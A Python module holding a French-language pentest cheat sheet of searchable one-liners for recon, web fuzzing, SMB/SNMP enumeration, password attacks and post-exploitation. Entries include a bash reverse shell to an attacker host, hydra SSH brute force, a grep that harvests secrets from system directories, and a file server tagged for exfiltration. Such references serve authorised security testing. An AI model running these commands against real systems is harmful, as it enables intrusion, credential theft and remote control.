"""Cheat-sheet pentest intégrée : one-liners classés et cherchables."""

from __future__ import annotations

CHEATS: list[dict] = [
    # ---------------- recon
    {"cat": "recon", "name": "Sous-domaines via crt.sh", "tags": ["subdomain", "dns", "passif"],
     "cmd": "curl -s 'https://crt.sh/?q=%25.{domaine}&output=json' | jq -r '.[].name_value' | sort -u"},
    {"cat": "recon", "name": "Résolution rapide d'une liste d'hôtes", "tags": ["dns", "batch"],
     "cmd": "while read h; do host \"$h\" | grep -q 'has address' && echo \"$h OK\"; done < hostes.txt"},
    {"cat": "recon", "name": "Fingerprint HTTP rapide", "tags": ["http", "headers"],
     "cmd": "curl -sI https://{cible} | grep -Ei 'server|x-powered|x-frame|strict-transport'"},
    {"cat": "recon", "name": "Nmap top ports + bannières", "tags": ["nmap", "ports"],
     "cmd": "nmap -sV --top-ports 1000 -T4 {cible}"},
    {"cat": "recon", "name": "Nmap UDP rapide", "tags": ["nmap", "udp"],
     "cmd": "nmap -sU --top-ports 50 {cible}"},
    {"cat": "recon", "name": "Wayback URLs d'un domaine", "tags": ["wayback", "urls", "passif"],
     "cmd": "curl -s 'http://web.archive.org/cdx/search/cdx?url=*.{domaine}/*&output=text&fl=original&collapse=urlkey' | sort -u"},
    {"cat": "recon", "name": "Google dorks de base", "tags": ["dork", "google", "osint"],
     "cmd": "site:{domaine} -www  |  site:{domaine} ext:env OR ext:sql OR ext:log OR ext:bak"},

    # ---------------- web
    {"cat": "web", "name": "Découverte de répertoires", "tags": ["dirsearch", "fuzz", "dirs"],
     "cmd": "dirsearch -u https://{cible} -e php,asp,aspx,jsp,html,js,bak,zip -t 20"},
    {"cat": "web", "name": "Fuzz de paramètres avec ffuf", "tags": ["ffuf", "fuzz", "params"],
     "cmd": "ffuf -u 'https://{cible}/?FUZZ=test' -w /usr/share/seclists/Discovery/Web-Parameters/burp-parameter-names.txt -mc 200 -fs 0"},
    {"cat": "web", "name": "Vhost / sous-domaines par brute-force", "tags": ["ffuf", "vhost"],
     "cmd": "ffuf -u https://{cible} -H 'Host: FUZZ.{domaine}' -w sous-domaines.txt -fs 1234"},
    {"cat": "web", "name": "Scan nuclei (templates cve + exposures)", "tags": ["nuclei", "cve", "vulns"],
     "cmd": "nuclei -u https://{cible} -severity low,medium,high,critical -silent"},
    {"cat": "web", "name": "Curl : tests d'en-têtes de sécurité", "tags": ["curl", "headers", "audit"],
     "cmd": "for h in Strict-Transport-Security Content-Security-Policy X-Frame-Options X-Content-Type-Options; do curl -sI https://{cible} | grep -qi \"$h\" || echo \"MANQUANT: $h\"; done"},
    {"cat": "web", "name": "Fichiers sensibles courants", "tags": ["env", "git", "backup"],
     "cmd": "for p in .env .git/HEAD backup.zip dump.sql phpinfo.php server-status; do code=$(curl -s -o /dev/null -w '%{http_code}' https://{cible}/$p); [ \"$code\" = 200 ] && echo \"EXPOSE: /$p\"; done"},
    {"cat": "web", "name": "Détection de SQLi basique (erreurs)", "tags": ["sqli", "injection"],
     "cmd": "curl -s \"https://{cible}/page?id=1'\" | grep -Ei 'sql|syntax|mysql|oracle|pg_' && echo '== ERREUR SQL DETECTEE =='"},
    {"cat": "web", "name": "Sonde CORS permissive", "tags": ["cors", "headers"],
     "cmd": "curl -sI -H 'Origin: https://evil.example' https://{cible} | grep -i 'access-control-allow'"},

    # ---------------- réseau
    {"cat": "reseau", "name": "SMB : shares ouverts", "tags": ["smb", "smbclient", "445"],
     "cmd": "smbclient -L //{cible} -N"},
    {"cat": "reseau", "name": "Énumération SNMP", "tags": ["snmp", "161"],
     "cmd": "snmpwalk -v2c -c public {cible}"},
    {"cat": "reseau", "name": "Banner grabbing multi-ports", "tags": ["banner", "nc"],
     "cmd": "for p in 21 22 25 80 110 443 3306 8080; do echo \"[$p] $(timeout 3 bash -c \"echo | nc -w2 {cible} $p\" | head -1)\"; done"},
    {"cat": "reseau", "name": "Trace rapide jusqu'à la cible", "tags": ["traceroute", "route"],
     "cmd": "traceroute -n -w 1 -q 1 {cible}"},

    # ---------------- mots de passe
    {"cat": "passwd", "name": "Hydra SSH (légal : périmètre autorisé !)", "tags": ["hydra", "ssh", "bruteforce"],
     "cmd": "hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 {cible} ssh"},
    {"cat": "passwd", "name": "Hashes SHA-256 avec john", "tags": ["john", "crack"],
     "cmd": "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt"},
    {"cat": "passwd", "name": "Génération de wordlist ciblée (cewl)", "tags": ["cewl", "wordlist"],
     "cmd": "cewl -d 2 -m 5 https://{cible} -w mots-cles.txt"},

    # ---------------- privesc / post
    {"cat": "privesc", "name": "Contrôles Linux rapides après accès", "tags": ["linux", "privesc", "post"],
     "cmd": "id; sudo -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null | head -20; crontab -l 2>/dev/null"},
    {"cat": "privesc", "name": "Capacités Linux inhabituelles", "tags": ["linux", "capabilities"],
     "cmd": "getcap -r / 2>/dev/null | grep -v '^/usr'"},
    {"cat": "privesc", "name": "Tâches planifiées mondiales", "tags": ["linux", "cron"],
     "cmd": "cat /etc/crontab; ls -la /etc/cron*"},
    {"cat": "privesc", "name": "Recherche rapide de secrets dans les fichiers", "tags": ["secrets", "grep"],
     "cmd": "grep -RniE '(password|passwd|api[_-]?key|secret|token)\\s*[:=]' /home /var/www /etc 2>/dev/null | head -40"},

    # ---------------- divers
    {"cat": "divers", "name": "Encoder une charge en URL", "tags": ["encode", "url"],
     "cmd": "python3 -c \"import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))\" 'ma charge ici'"},
    {"cat": "divers", "name": "Serveur de transfert de fichiers rapide", "tags": ["http", "exfil", "upload"],
     "cmd": "python3 -m http.server 8000 --bind 0.0.0.0  # à la racine du dossier à servir"},
    {"cat": "divers", "name": "Shell inversé simple (bash)", "tags": ["reverse", "shell"],
     "cmd": "bash -i >& /dev/tcp/{attaqueur}/4444 0>&1  # écoute : nc -lvnp 4444"},
    {"cat": "divers", "name": "Tunnel chiffré rapide (SSH)", "tags": ["ssh", "tunnel", "pivot"],
     "cmd": "ssh -L 8080:127.0.0.1:80 utilisateur@relais  # 8080 local → 80 distant"},
]


def search(query: str, category: str | None = None) -> list[dict]:
    """Recherche plein texte insensible à la casse sur nom, tags, commande et catégorie."""
    query = query.lower().strip()
    results = []
    for entry in CHEATS:
        if category and entry["cat"] != category:
            continue
        haystack = " ".join([entry["name"], entry["cat"], " ".join(entry["tags"]), entry["cmd"]])
        if not query or query in haystack.lower():
            results.append(entry)
    return results


def categories() -> list[str]:
    return sorted({e["cat"] for e in CHEATS})
